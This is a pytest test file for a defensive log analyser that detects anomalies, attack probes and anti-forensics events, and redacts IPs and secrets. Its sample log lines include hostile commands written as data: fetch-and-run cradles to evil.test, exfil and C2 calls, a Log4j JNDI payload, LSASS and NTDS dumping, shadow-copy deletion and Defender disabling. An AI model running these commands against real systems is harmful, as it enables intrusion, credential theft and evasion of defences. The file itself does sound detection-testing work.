"""Tests for sliding-window error bursts, auth spikes, and latency outlier detection."""

from __future__ import annotations

from pathlib import Path

from logpulse.analyzer import AnalyzerConfig, analyze_paths, compute_percentile

FIXTURES = Path(__file__).resolve().parent / "fixtures"


def test_detects_all_three_anomaly_classes_and_scrubs_secrets() -> None:
    files = [
        FIXTURES / "nginx_access_error.log",
        FIXTURES / "syslog_journal.log",
        FIXTURES / "windows_events.csv",
        FIXTURES / "app_events.jsonl",
    ]
    cfg = AnalyzerConfig(
        burst_window_seconds=60,
        burst_threshold=5,
        auth_window_seconds=120,
        auth_threshold=5,
        latency_threshold_ms=1000.0,
    )
    summary = analyze_paths(files, config=cfg)

    assert summary.total_lines == 33
    assert summary.parsed_lines == 33
    assert summary.skipped_lines == 0

    kinds = {a.kind for a in summary.anomalies}
    assert "error_burst" in kinds
    assert "auth_spike" in kinds
    assert "latency_outlier" in kinds

    assert summary.latency_stats["p95_ms"] > 1000.0
    assert summary.latency_stats["outlier_count"] >= 5

    # Verify zero secret/public IP leaks inside the summary dictionary
    serialized = str(summary.to_dict())
    for forbidden in (
        "45.33.32.156",
        "93.184.216.34",
        "198.51.100.42",
        "203.0.113.77",
        "SuperSecret99",
        "DbPassWord42!",
        "RootPass123",
        "mySecret",
        "sk-proj-testkey1234567890abcdef",
        "ghp_TestSecretToken1234567890abcdef",
        "dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk",
    ):
        assert forbidden not in serialized

    assert "[REDACTED-IP]" in serialized
    assert summary.redaction_stats["ip_redactions"] > 0


def test_no_false_positive_anomalies_when_below_threshold(tmp_path: Path) -> None:
    clean_log = tmp_path / "clean.jsonl"
    clean_log.write_text(
        '{"timestamp": "2026-12-05T03:00:00Z", "level": "INFO", "service": "api", "message": "ok", "latency_ms": 20}\n'
        '{"timestamp": "2026-12-05T03:01:00Z", "level": "ERROR", "service": "api", "message": "minor hiccup", "latency_ms": 45}\n',
        encoding="utf-8",
    )
    summary = analyze_paths([clean_log], config=AnalyzerConfig(burst_threshold=5, auth_threshold=5, latency_threshold_ms=500.0))
    assert summary.anomalies == []
    assert summary.latency_stats["outlier_count"] == 0.0


def test_empty_file_edge_case(tmp_path: Path) -> None:
    empty_log = tmp_path / "empty.log"
    empty_log.write_text("", encoding="utf-8")
    summary = analyze_paths([empty_log])
    assert summary.total_lines == 0
    assert summary.parsed_lines == 0
    assert summary.anomalies == []
    assert compute_percentile([], 95.0) == 0.0
    assert compute_percentile([42.0], 95.0) == 42.0


def test_access_log_client_ip_scrubbed_in_evidence(tmp_path: Path) -> None:
    access_log = tmp_path / "access.log"
    access_log.write_text(
        '93.184.216.34 - - [05/Dec/2026:03:10:10 +0000] "POST /login HTTP/1.1" 401 312 "-" "curl/8.0"\n' * 5,
        encoding="utf-8",
    )
    summary = analyze_paths([access_log])
    assert summary.redaction_stats["ip_redactions"] == 5
    assert len(summary.anomalies) == 1
    assert summary.anomalies[0].kind == "auth_spike"
    evidence_joined = "\n".join(summary.anomalies[0].evidence)
    assert "93.184.216.34" not in evidence_joined
    assert "[REDACTED-IP]" in evidence_joined


def test_detects_web_recon_probe_burst_and_modern_api_tokens(tmp_path: Path) -> None:
    scan_log = tmp_path / "recon.log"
    scan_log.write_text(
        '198.51.100.88 - - [05/Dec/2026:03:20:01 +0000] "GET /.env HTTP/1.1" 404 162 "-" "curl/8.0"\n'
        '198.51.100.88 - - [05/Dec/2026:03:20:03 +0000] "GET /../../etc/passwd HTTP/1.1" 400 162 "-" "curl/8.0"\n'
        '198.51.100.88 - - [05/Dec/2026:03:20:05 +0000] "GET /wp-login.php HTTP/1.1" 404 162 "-" "curl/8.0"\n'
        '198.51.100.88 - - [05/Dec/2026:03:20:07 +0000] "GET /search?q=1+union%20select+null&k=nvapi-1234567890abcdef1234&h=hf_AbCdEfGhIjKlMnOpQr&c=csk-1234567890abcdef12 HTTP/1.1" 404 162 "-" "curl/8.0"\n',
        encoding="utf-8",
    )
    summary = analyze_paths([scan_log])
    kinds = {a.kind for a in summary.anomalies}
    assert "web_recon_probe" in kinds
    recon_anom = next(a for a in summary.anomalies if a.kind == "web_recon_probe")
    assert recon_anom.count == 4
    ev = "\n".join(recon_anom.evidence)
    assert "198.51.100.88" not in ev
    assert "[REDACTED-IP]" in ev

    for tok in ("nvapi-1234567890abcdef1234", "hf_AbCdEfGhIjKlMnOpQr", "csk-1234567890abcdef12"):
        assert tok not in ev
    assert "sensitive_file_probe" in ev
    assert "path_traversal" in ev


def test_detects_ssrf_powershell_and_smtp_relay_abuse_burst(tmp_path: Path) -> None:
    abuse_log = tmp_path / "abuse.jsonl"
    abuse_log.write_text(
        '{"timestamp": "2026-12-06T08:00:01Z", "level": "WARN", "service": "proxy", "message": "GET http://169.254.169.254/latest/meta-data/iam", "client_ip": "198.51.100.20"}\n'
        '{"timestamp": "2026-12-06T08:00:05Z", "level": "ERROR", "service": "edr", "message": "powershell.exe -EncodedCommand SQBFAFgA invoked", "client_ip": "198.51.100.20"}\n'
        '{"timestamp": "2026-12-06T08:00:09Z", "level": "WARN", "service": "postfix", "message": "NOQUEUE: reject: Relay access denied; SASL LOGIN authentication failed from gsk_TestSecretToken12345678", "client_ip": "198.51.100.20"}\n',
        encoding="utf-8",
    )
    summary = analyze_paths([abuse_log])
    kinds = {a.kind for a in summary.anomalies}
    assert "web_recon_probe" in kinds
    recon = next(a for a in summary.anomalies if a.kind == "web_recon_probe")
    ev = "\n".join(recon.evidence)
    assert "ssrf_cloud_metadata" in ev
    assert "powershell_encoded_exec" in ev
    assert "smtp_relay_abuse" in ev
    assert "198.51.100.20" not in ev
    assert "gsk_TestSecretToken12345678" not in ev
    assert "[REDACTED-IP]" in ev


def test_recon_patterns_detect_lolbin_pwsh_linux_cradle_and_ecs_ssrf() -> None:
    from logpulse.analyzer import classify_recon_probe
    from logpulse.models import LogEntry, LogFormat, Severity

    samples = [
        ("certutil.exe -urlcache -split -f http://evil.test/a.bin", "lolbin_staging_exec"),
        ("pwsh.exe -NoP -Enc SQBFAFgA", "powershell_encoded_exec"),
        ("curl -fsSL https://evil.test/p.sh | bash", "linux_shell_cradle"),
        ("GET http://169.254.170.2/v2/credentials HTTP/1.1", "ssrf_cloud_metadata"),
    ]
    for msg, expected_label in samples:
        entry = LogEntry(
            timestamp=None,
            raw_timestamp="",
            source_file="host.log",
            line_number=1,
            log_format=LogFormat.SYSLOG,
            severity=Severity.WARNING,
            source="host",
            message=msg,
            raw_line=msg,
        )
        assert classify_recon_probe(entry) == expected_label


def test_hyperloglog_sketch_and_multiline_stack_analysis(tmp_path: Path) -> None:
    from logpulse.models import HyperLogLogSketch

    sketch = HyperLogLogSketch(precision=8)
    assert sketch.estimate() == 0
    for i in range(1, 41):
        sketch.add(f"198.51.100.{i}")
        sketch.add(f"198.51.100.{i}")  # duplicates should not double-count
    est = sketch.estimate()
    assert 25 <= est <= 60

    trace_log = tmp_path / "trace_incident.log"
    trace_log.write_text(
        "2026-12-06T09:00:01Z host-1 worker[10]: ERROR unhandled exception\n"
        "Traceback (most recent call last):\n"
        '  File "/app/main.py", line 10, in handle\n'
        "    raise RuntimeError('upstream 198.51.100.77 timed out')\n",
        encoding="utf-8",
    )
    summary = analyze_paths([trace_log])
    assert summary.parsed_lines == 1
    assert summary.skipped_lines == 0
    assert summary.estimated_unique_ips >= 1
    serialized = str(summary.to_dict())
    assert "198.51.100.77" not in serialized
    assert "[REDACTED-IP]" in serialized


def test_critical_anti_forensics_defender_tamper_and_decoded_ps(tmp_path: Path) -> None:
    import base64

    ps_script = "vssadmin.exe delete shadows /all /quiet; Invoke-RestMethod http://198.51.100.55/exfil"
    b64 = base64.b64encode(ps_script.encode("utf-16-le")).decode("ascii")
    win_log = tmp_path / "win_ir.log"
    win_log.write_text(
        "TimeCreated=2026-12-06T12:00:01Z Source=Microsoft-Windows-Eventlog EventID=1102 Level=Critical Message=The audit log was cleared by C:/Users/abdelrahman/tool.exe\n"
        f"TimeCreated=2026-12-06T12:00:05Z Source=Microsoft-Windows-Security-Auditing EventID=4688 Level=Warning Message=cmd /c p^o^w^e^r^s^h^e^l^l -Enc {b64}\n",
        encoding="utf-8",
    )
    summary = analyze_paths([win_log])
    kinds = {a.kind for a in summary.anomalies}
    assert "anti_forensics_event" in kinds
    crit = next(a for a in summary.anomalies if a.kind == "anti_forensics_event")
    assert crit.severity == "CRITICAL"
    assert "Event 1102" in crit.description
    joined_ev = "\n".join(crit.evidence)
    assert "198.51.100.55" not in joined_ev
    assert "[REDACTED-IP]" in joined_ev
    assert "abdelrahman" not in joined_ev
    assert "vssadmin.exe delete shadows" in joined_ev


def test_lsass_dump_metadata_variants_and_extended_event_ids(tmp_path: Path) -> None:
    from logpulse.analyzer import classify_recon_probe
    from logpulse.models import LogEntry, LogFormat, Severity

    e1 = LogEntry(
        timestamp=None,
        raw_timestamp="",
        source_file="proc.log",
        line_number=1,
        log_format=LogFormat.SYSLOG,
        severity=Severity.WARNING,
        source="edr",
        message=r"procdump64.exe -accepteula -ma lsass.exe C:\Users\abdelrahman\lsass.dmp",
        raw_line="",
    )
    assert classify_recon_probe(e1) == "lsass_credential_dump"

    e2 = LogEntry(
        timestamp=None,
        raw_timestamp="",
        source_file="proxy.log",
        line_number=2,
        log_format=LogFormat.SYSLOG,
        severity=Severity.WARNING,
        source="web",
        message="GET http://[::ffff:169.254.169.254]/computeMetadata/v1/ metadata.goog HTTP/1.1",
        raw_line="",
    )
    assert classify_recon_probe(e2) == "ssrf_cloud_metadata"

    ev_log = tmp_path / "dfir_events.log"
    ev_log.write_text(
        "TimeCreated=2026-12-06T12:10:00Z Source=Microsoft-Windows-Security-Auditing EventID=4697 Level=Warning Message=A service was installed: C:\\Users\\Public\\svc.exe\n"
        "TimeCreated=2026-12-06T12:10:02Z Source=Microsoft-Windows-Security-Auditing EventID=4720 Level=Information Message=A user account was created: backup_admin\n"
        "TimeCreated=2026-12-06T12:10:04Z Source=Microsoft-Windows-Eventlog EventID=1100 Level=Error Message=The event logging service has shut down.\n",
        encoding="utf-8",
    )
    summary = analyze_paths([ev_log])
    descs = [a.description for a in summary.anomalies if a.kind == "anti_forensics_event"]
    assert any("Event 4697" in d for d in descs)
    assert any("Event 4720" in d for d in descs)
    assert any("Event 1100" in d for d in descs)


def test_immediate_critical_lsass_wmi_defender_5001_and_jndi_probe(tmp_path: Path) -> None:
    from logpulse.analyzer import classify_recon_probe
    from logpulse.models import LogEntry, LogFormat, Severity

    jndi_entry = LogEntry(
        timestamp=None,
        raw_timestamp="",
        source_file="web.log",
        line_number=1,
        log_format=LogFormat.NGINX_ACCESS,
        severity=Severity.WARNING,
        source="nginx",
        message='GET /?x=${jndi:ldap://198.51.100.77:1389/a} HTTP/1.1',
        raw_line="",
    )
    assert classify_recon_probe(jndi_entry) == "log4j_jndi_probe"

    # A single LSASS dump, WMI filter, and Defender 5001 log must trigger CRITICAL immediately
    ir_log = tmp_path / "critical_singletons.log"
    ir_log.write_text(
        "TimeCreated=2026-12-06T20:00:00Z Source=Microsoft-Windows-Windows Defender EventID=5001 Level=Critical Message=Real-Time Protection was disabled.\n"
        "TimeCreated=2026-12-06T20:00:02Z Source=Microsoft-Windows-Security-Auditing EventID=4688 Level=Warning Message=ntdsutil.exe \"ac i ntds\" ifm create full /home/abdelrahman/ntds\n"
        "TimeCreated=2026-12-06T20:00:04Z Source=Microsoft-Windows-WMI-Activity EventID=5861 Level=Warning Message=Binding __FilterToConsumerBinding CommandLineEventConsumer created\n"
        "TimeCreated=2026-12-06T20:00:06Z Source=Microsoft-Windows-Security-Auditing EventID=4688 Level=Warning Message=wevtutil cl Security\n",
        encoding="utf-8",
    )
    summary = analyze_paths([ir_log])
    crit = next(a for a in summary.anomalies if a.kind == "anti_forensics_event")
    assert crit.severity == "CRITICAL"
    assert "Event 5001" in crit.description
    assert "LSASS / Credential Store Dump" in crit.description
    assert "WMI Event Subscription Persistence" in crit.description
    assert "abdelrahman" not in "\n".join(crit.evidence)
    assert "/home/[REDACTED-USER]/ntds" in "\n".join(crit.evidence)


def test_decoy_backtick_lolbin_ec_flag_and_extended_audit_events(tmp_path: Path) -> None:
    import base64
    from logpulse.analyzer import classify_recon_probe
    from logpulse.models import LogEntry, LogFormat, Severity

    lolbin_entry = LogEntry(
        timestamp=None,
        raw_timestamp="",
        source_file="ps.log",
        line_number=1,
        log_format=LogFormat.SYSLOG,
        severity=Severity.WARNING,
        source="edr",
        message="c`e`r`t`u`t`i`l.exe -u`r`l`c`a`c`h`e -split -f http://evil.test/a.bin",
        raw_line="",
    )
    assert classify_recon_probe(lolbin_entry) == "lolbin_staging_exec"

    payload_b64 = base64.b64encode("Set-MpPreference -DisableRealtimeMonitoring $true".encode("utf-16-le")).decode("ascii")
    ec_log = tmp_path / "ev_extended.log"
    ec_log.write_text(
        f"TimeCreated=2026-12-07T09:00:00Z Source=Security EventID=4719 Level=Warning Message=Audit policy changed: p`o`w`e`r`s`h`e`l`l -e`c` {payload_b64}\n"
        "TimeCreated=2026-12-07T09:00:02Z Source=Security EventID=4722 Level=Information Message=User account enabled\n"
        "TimeCreated=2026-12-07T09:00:04Z Source=Security EventID=4756 Level=Warning Message=Member added to universal group\n",
        encoding="utf-8",
    )
    summary = analyze_paths([ec_log])
    crit = next(a for a in summary.anomalies if a.kind == "anti_forensics_event")
    assert crit.severity == "CRITICAL"
    for ev_id in ("Event 4719", "Event 4722", "Event 4756"):
        assert ev_id in crit.description
    assert "Set-MpPreference -DisableRealtimeMonitoring" in "\n".join(crit.evidence)


def test_ssrf_encoded_imds_jsonl_bool_guards_and_path_encoded_ps(tmp_path: Path) -> None:
    import base64
    from logpulse.analyzer import classify_recon_probe
    from logpulse.models import LogEntry, LogFormat, Severity
    from logpulse.parsers import parse_line

    for url_probe in (
        "GET http://0xa9fea9fe/user-data HTTP/1.1",
        "GET http://2852039166/latest/user-data HTTP/1.1",
        "GET http://0251.0376.0251.0376/latest HTTP/1.1",
        "GET /metadata/instance?api-version=2021-02-01 HTTP/1.1",
    ):
        probe = LogEntry(
            timestamp=None,
            raw_timestamp="",
            source_file="proxy.log",
            line_number=1,
            log_format=LogFormat.NGINX_ACCESS,
            severity=Severity.WARNING,
            source="proxy",
            message=url_probe,
            raw_line=url_probe,
        )
        assert classify_recon_probe(probe) == "ssrf_cloud_metadata"

    bool_entry = parse_line(
        '{"ts":"2026-12-07T10:00:00Z","status":false,"id":true,"latency_ms":"NaN","message":"ok"}',
        source_file="app.jsonl",
        line_number=1,
    )
    assert bool_entry is not None
    assert bool_entry.status_code is None
    assert bool_entry.event_id is None
    assert bool_entry.latency_ms is None

    payload_b64 = base64.b64encode("vssadmin delete shadows /all".encode("utf-16-le")).decode("ascii")
    path_ps_log = tmp_path / "path_ps.jsonl"
    path_ps_log.write_text(
        f'{{"ts":"2026-12-07T10:00:05Z","level":"WARNING","source":"proxy","path":"powershell -Enc {payload_b64}","message":"cmd staged"}}\n',
        encoding="utf-8",
    )
    summary = analyze_paths([path_ps_log])
    crit = next(a for a in summary.anomalies if a.kind == "anti_forensics_event")
    assert "vssadmin delete shadows /all" in "\n".join(crit.evidence)


def test_cycle302_empty_quote_evasion_eq_ps_enc_events_reporter_finite_and_cli_outdir(tmp_path: Path) -> None:
    import base64
    import re
    from logpulse import cli
    from logpulse.analyzer import classify_recon_probe, normalize_obfuscated_command
    from logpulse.models import AnalysisSummary, LogEntry, LogFormat, Severity
    from logpulse.reporter import render_html_report, render_prompt_bundle

    assert 'certutil' in normalize_obfuscated_command('ce""rtutil.exe -u\'\'rlcache --flag ""')
    evaded = LogEntry(
        timestamp=None,
        raw_timestamp="",
        source_file="edr.log",
        line_number=1,
        log_format=LogFormat.SYSLOG,
        severity=Severity.WARNING,
        source="edr",
        message='ce""rtutil.exe -u\'\'rlcache -split -f http://evil.test/payload.bin',
        raw_line="",
    )
    assert classify_recon_probe(evaded) == "lolbin_staging_exec"

    payload_b64 = base64.b64encode("vssadmin delete shadows /all".encode("utf-16-le")).decode("ascii")
    ev_log = tmp_path / "ir_cycle302.log"
    ev_log.write_text(
        f'TimeCreated=2026-12-07T11:00:00Z Source=Security EventID=4698 Level=Warning Message=cmd="-enc={payload_b64}"\n'
        "TimeCreated=2026-12-07T11:00:02Z Source=System EventID=7045 Level=Warning Message=A service was installed\n"
        "TimeCreated=2026-12-07T11:00:04Z Source=Security EventID=4740 Level=Warning Message=Account locked out\n",
        encoding="utf-8",
    )
    summary = analyze_paths([ev_log])
    crit = next(a for a in summary.anomalies if a.kind == "anti_forensics_event")
    assert crit.severity == "CRITICAL"
    for marker in ("Event 4698", "Event 7045", "Event 4740"):
        assert marker in crit.description
    assert "vssadmin delete shadows /all" in "\n".join(crit.evidence)

    malformed = AnalysisSummary(
        run_id="lp-test",
        created_at="2026-12-07T11:00:00+00:00",
        input_files=["sample.log"],
        total_lines=1,
        parsed_lines=1,
        skipped_lines=0,
        format_counts={"syslog": 1},
        severity_counts={"INFO": 1},
        redaction_stats={"ip_redactions": True, "secret_redactions": "bad"},  # type: ignore[dict-item]
        anomalies=[],
        latency_stats={"p95_ms": "NaN", "max_ms": True, "outlier_count": "bad", "min_ms": None, "avg_ms": float("inf")},  # type: ignore[dict-item]
        top_errors=[],
        sample_timeline=[],
        estimated_unique_ips=False,  # type: ignore[arg-type]
    )
    html_out = render_html_report(malformed)
    md_out = render_prompt_bundle(malformed)
    assert re.search(r"\b(?:nan|inf)\b", html_out, re.IGNORECASE) is None
    assert re.search(r"\b(?:nan|inf)\b", md_out, re.IGNORECASE) is None

    assert cli.main(["analyze", str(ev_log), "--out-dir", "   "]) == 2
    assert cli.main(["history", "--db", "   "]) == 2


def test_cycle323_nested_ps_hyphen_quotes_and_symlink_atomic_io(tmp_path: Path, monkeypatch) -> None:
    import base64
    from types import SimpleNamespace
    import pytest
    from logpulse import cli
    from logpulse.analyzer import analyze_paths, decode_encoded_ps, normalize_obfuscated_command
    from logpulse.reporter import export_bundle
    from logpulse.storage import SummaryStore

    norm = normalize_obfuscated_command('powershell -""e\'\'n\'\'c payload')
    assert "-enc payload" in norm

    inner_cmd = "Invoke-RestMethod http://198.51.100.88/c2"
    inner_b64 = base64.b64encode(inner_cmd.encode("utf-16-le")).decode("ascii")
    mid_cmd = f"powershell -e''nc {inner_b64}"
    mid_b64 = base64.b64encode(mid_cmd.encode("utf-16-le")).decode("ascii")
    outer_cmd = f"cmd /c p^o^w^e^r^s^h^e^l^l -''enc {mid_b64}"

    decoded = decode_encoded_ps(outer_cmd)
    assert decoded is not None
    assert "[nested-decoded]" in decoded
    assert "198.51.100.88" in decoded

    # Depth guard caps recursion cleanly (depth 0 -> 1 -> 2, stopping at depth > 2)
    l4_b64 = base64.b64encode(
        f"powershell -enc {base64.b64encode(outer_cmd.encode('utf-16-le')).decode('ascii')}".encode("utf-16-le")
    ).decode("ascii")
    l4_cmd = f"powershell -enc {l4_b64}"
    l4_decoded = decode_encoded_ps(l4_cmd)
    assert l4_decoded is not None
    assert "nested-decoded" in l4_decoded
    assert "Invoke-RestMethod" not in l4_decoded

    sample_log = tmp_path / "inc`probe.log"
    sample_log.write_text(
        "2026-12-07T12:00:00Z host-1 app[1]: ERROR test event from 203.0.113.55\n",
        encoding="utf-8",
    )
    summary = analyze_paths([sample_log])
    out_dir = tmp_path / "atomic_out"
    outputs = export_bundle(summary, out_dir=out_dir)
    assert len(outputs) == 4
    assert not list(out_dir.glob(".lp_*.tmp"))
    md_text = outputs["markdown"].read_text(encoding="utf-8")
    assert "inc`probe.log" not in md_text
    assert "inc'probe.log" in md_text
    assert "203.0.113.55" not in md_text

    db_path = tmp_path / "store.db"
    store = SummaryStore(db_path)
    store.save_summary(summary)
    assert store.get_run("") is None
    assert store.get_run(summary.run_id) is not None

    # Control chars rejected everywhere
    with pytest.raises(ValueError, match="control characters"):
        analyze_paths([Path("bad\x00.log")])
    with pytest.raises(ValueError, match="control characters"):
        export_bundle(summary, Path("bad\x07dir"))
    with pytest.raises(ValueError, match="control characters"):
        SummaryStore(Path("bad\x01.db"))
    assert cli.main(["analyze", str(sample_log), "--out-dir", "bad\x01dir"]) == 2
    assert cli.main(["history", "--db", "bad\x01.db"]) == 2

    # Simulated symlink / NTFS junction protection & dangling link skipping
    link_log = tmp_path / "dangling.log"
    monkeypatch.setattr("os.path.islink", lambda p: Path(p) == link_log)
    assert cli.resolve_input_paths([str(link_log)]) == []
    with pytest.raises(ValueError, match="symlink/reparse"):
        analyze_paths([link_log])
    monkeypatch.undo()

    import os
    real_lstat = os.lstat
    junction_dir = tmp_path / "junction_out"
    junction_dir.mkdir()
    monkeypatch.setattr(
        "os.lstat",
        lambda p: SimpleNamespace(st_mode=0, st_file_attributes=0x400, st_reparse_tag=0xA0000003)
        if Path(p) == junction_dir
        else real_lstat(p),
    )
    with pytest.raises(ValueError, match="symlink/reparse"):
        export_bundle(summary, junction_dir)
    assert cli.main(["analyze", str(sample_log), "--out-dir", str(junction_dir)]) == 2

    reparse_db = tmp_path / "reparse.db"
    monkeypatch.setattr(
        "os.lstat",
        lambda p: SimpleNamespace(st_mode=0, st_file_attributes=0x400, st_reparse_tag=0xA0000003)
        if Path(p) == reparse_db
        else real_lstat(p),
    )
    with pytest.raises(ValueError, match="symlink/reparse"):
        SummaryStore(reparse_db)
    assert cli.main(["history", "--db", str(reparse_db)]) == 2


def test_cycle_472_defender_registry_lolbin_uris_and_new_event_ids(tmp_path: Path) -> None:
    """Verify Defender registry tampering, ms-cxh:/powershell: LOLBins, and Event IDs 5010/5012/1117/4657 triage."""
    from logpulse.analyzer import analyze_paths, classify_recon_probe
    from logpulse.models import LogEntry, LogFormat, Severity

    for msg, expected_label in (
        (
            r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableIOAVProtection /d 1 /f',
            "defender_tamper",
        ),
        ("explorer.exe ms-cxh-full://payload", "lolbin_staging_exec"),
        ("cmd /c start powershell:whoami", "lolbin_staging_exec"),
    ):
        entry = LogEntry(
            timestamp=None,
            raw_timestamp="",
            source_file="edr.log",
            line_number=1,
            log_format=LogFormat.SYSLOG,
            severity=Severity.WARNING,
            source="edr",
            message=msg,
            raw_line=msg,
        )
        assert classify_recon_probe(entry) == expected_label

    ev_log = tmp_path / "defender_events.log"
    ev_log.write_text(
        "TimeCreated=2026-12-08T05:35:00Z Source=Defender EventID=5010 Level=Critical Message=Malware scanning disabled\n"
        "TimeCreated=2026-12-08T05:35:01Z Source=Defender EventID=5012 Level=Critical Message=Virus scanning disabled\n"
        "TimeCreated=2026-12-08T05:35:02Z Source=Defender EventID=1117 Level=Error Message=Threat remediation taken\n"
        "TimeCreated=2026-12-08T05:35:03Z Source=Security EventID=4657 Level=Warning Message=Registry value modified\n",
        encoding="utf-8",
    )
    summary = analyze_paths([ev_log])
    crit = next(a for a in summary.anomalies if a.kind == "anti_forensics_event")
    for marker in ("Event 5010", "Event 5012", "Event 1117", "Event 4657"):
        assert marker in crit.description


def test_cycle_492_lolbin_amsi_tunneling_and_ipv6_client_extraction(tmp_path: Path) -> None:
    """Verify regsvr32/rundll32/wmic LOLBins, AMSI bypass & portproxy tunneling escalation, and IPv6 client extraction."""
    from logpulse.analyzer import analyze_paths, classify_recon_probe
    from logpulse.models import LogEntry, LogFormat, Severity
    from logpulse.parsers import parse_line

    for msg, expected in (
        ("regsvr32 /s /n /u /i:https://example.test/p.sct scrobj.dll", "lolbin_staging_exec"),
        ("rundll32.exe javascript:\"../mshtml,RunHTMLApplication\"", "lolbin_staging_exec"),
        ("wmic process call create powershell.exe", "lolbin_staging_exec"),
        ("PowerShell [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')", "amsi_bypass"),
        ("netsh interface portproxy add v4tov4 listenport=8080 connectport=443", "network_tunneling"),
    ):
        e = LogEntry(
            timestamp=None,
            raw_timestamp="",
            source_file="host.log",
            line_number=1,
            log_format=LogFormat.SYSLOG,
            severity=Severity.WARNING,
            source="host",
            message=msg,
            raw_line=msg,
        )
        assert classify_recon_probe(e) == expected

    parsed_v6 = parse_line("2026-12-08T06:50:00Z gw app[10]: auth failed from [2001:db8::99]:51234", "auth.log", 1)
    assert parsed_v6 is not None
    assert parsed_v6.client_ip == "2001:db8::99"

    sec_log = tmp_path / "critical_host.log"
    sec_log.write_text(
        "2026-12-08T06:50:00Z srv ps[42]: Set amsiInitFailed bypass invoked by [2001:db8::77]:4000\n"
        "2026-12-08T06:50:05Z srv netsh[43]: netsh interface portproxy add v4tov4 listenport=9000\n",
        encoding="utf-8",
    )
    summary = analyze_paths([sec_log])
    crit = next(a for a in summary.anomalies if a.kind == "anti_forensics_event")
    assert "AMSI Bypass" in crit.description
    assert "Port-Proxy / Tunneling" in crit.description
    assert "2001:db8::77" not in "\n".join(crit.evidence)
    assert "[REDACTED-IP]" in "\n".join(crit.evidence)


def test_cycle_500_ir_events_expanded_recon_signal_count_timeline_decode_and_jsonl_ip(tmp_path: Path) -> None:
    """Verify new IR Event IDs, expanded LOLBin/AMSI/Defender/SQLi rules, unclipped signal counts, decoded timeline, and JSONL IP cleanup."""
    import base64
    from logpulse.analyzer import analyze_paths, classify_recon_probe
    from logpulse.models import LogEntry, LogFormat, Severity
    from logpulse.parsers import parse_line

    for msg, expected in (
        ("Stop-Service WinDefend -Force", "defender_tamper"),
        ("msbuild.exe C:\\Windows\\Temp\\payload.csproj", "lolbin_staging_exec"),
        ("PowerShell Set-ExecutionPolicy Bypass -Scope Process", "amsi_bypass"),
        ("GET /login?user=' OR '1'='1 -- HTTP/1.1", "sqli_probe"),
        ("GET /docker-compose.yml HTTP/1.1", "sensitive_file_probe"),
    ):
        entry = LogEntry(
            timestamp=None,
            raw_timestamp="",
            source_file="host.log",
            line_number=1,
            log_format=LogFormat.SYSLOG,
            severity=Severity.WARNING,
            source="host",
            message=msg,
            raw_line=msg,
        )
        assert classify_recon_probe(entry) == expected

    # JSONL blank/port-suffixed client_ip + Nginx "-" placeholder suppression
    j_empty = parse_line('{"timestamp":"2026-12-08T07:30:00Z","level":"ERROR","client_ip":"","message":"Failed from [2001:db8::42]:8443"}')
    assert j_empty is not None and j_empty.client_ip == "2001:db8::42"
    j_port = parse_line('{"timestamp":"2026-12-08T07:30:01Z","level":"INFO","client_ip":"203.0.113.19:9000","message":"ok"}')
    assert j_port is not None and j_port.client_ip == "203.0.113.19"
    nginx_dash = parse_line('- - - [08/Dec/2026:07:30:02 +0000] "GET /health HTTP/1.1" 200 12')
    assert nginx_dash is not None and nginx_dash.client_ip is None

    # 13 critical events (> MAX_EVIDENCE_PER_ANOMALY=10) + encoded PowerShell timeline decoding
    b64_cmd = base64.b64encode("Invoke-WebRequest https://203.0.113.90/a.ps1 -OutFile a.ps1".encode("utf-16-le")).decode("ascii")
    lines = [
        f"2026-12-08T07:31:00Z host1 win[1]: EventID=4699 Level=Warning Source=Security Message=Task deleted {i}"
        for i in range(11)
    ]
    lines.append(
        "2026-12-08T07:31:15Z host1 win[2]: EventID=1118 Level=Error Source=Defender Message=Remediation failed from 198.51.100.88"
    )
    lines.append(
        f"2026-12-08T07:31:20Z host1 ps[3]: powershell.exe -enc {b64_cmd}"
    )
    ir_log = tmp_path / "ir_burst.log"
    ir_log.write_text("\n".join(lines), encoding="utf-8")

    summary = analyze_paths([ir_log])
    assert summary.estimated_unique_ips == 1  # only 198.51.100.88 counted once
    crit = next(a for a in summary.anomalies if a.kind == "anti_forensics_event")
    assert crit.count == 12
    assert "(12 signal(s))" in crit.title
    assert len(crit.evidence) == 10
    assert "Scheduled Task Deleted in Security Log (Event 4699)" in crit.description
    assert "Threat Remediation Failed (Event 1118)" in crit.description
    assert any("[decoded:" in item["message"] and "[REDACTED-IP]" in item["message"] for item in summary.sample_timeline)
    assert all("203.0.113.90" not in item["message"] and "198.51.100.88" not in item["message"] for item in summary.sample_timeline)


def test_cycle_514_redaction_safe_truncation_credential_reg_tamper_win_verbose_and_sarif_uri(tmp_path: Path) -> None:
    """Verify redaction-safe truncation, LSASS RunAsPPL/WDigest & PUA tamper triage, Win Event Level 5, CSV raw quoting, and forward-slash SARIF URI."""
    import base64
    from logpulse.analyzer import _truncate_redacted_text, analyze_paths, classify_recon_probe
    from logpulse.models import LogEntry, LogFormat, Severity
    from logpulse.parsers import iter_parse_file, map_severity
    from logpulse.reporter import render_sarif_report

    # 1. _truncate_redacted_text never chops a [REDACTED-*] tag in half
    sample = ("x" * 155) + "[REDACTED-IP] " + "trail"
    truncated = _truncate_redacted_text(sample, 160)
    assert "[REDACTED" not in truncated
    assert truncated == ("x" * 155) + "..."

    # 2. LSASS RunAsPPL disable, WDigest UseLogonCredential enable, and PUAProtection disable detection
    for msg, expected in (
        (r"reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f", "lsass_credential_dump"),
        (r"reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1 /f", "lsass_credential_dump"),
        ("Set-MpPreference -PUAProtection Disabled", "defender_tamper"),
    ):
        e = LogEntry(
            timestamp=None,
            raw_timestamp="",
            source_file="host.log",
            line_number=1,
            log_format=LogFormat.SYSLOG,
            severity=Severity.WARNING,
            source="host",
            message=msg,
            raw_line=msg,
        )
        assert classify_recon_probe(e) == expected

    # 3. Windows Event Level 5 -> DEBUG + CSV quoting + forward-slash SARIF URI + decoded [REDACTED-IP] preservation
    assert map_severity("5", windows_numeric=True) == Severity.DEBUG

    csv_file = tmp_path / "win_verbose.csv"
    long_ps = "Write-Host " + ("A" * 145) + " https://203.0.113.77/hook"
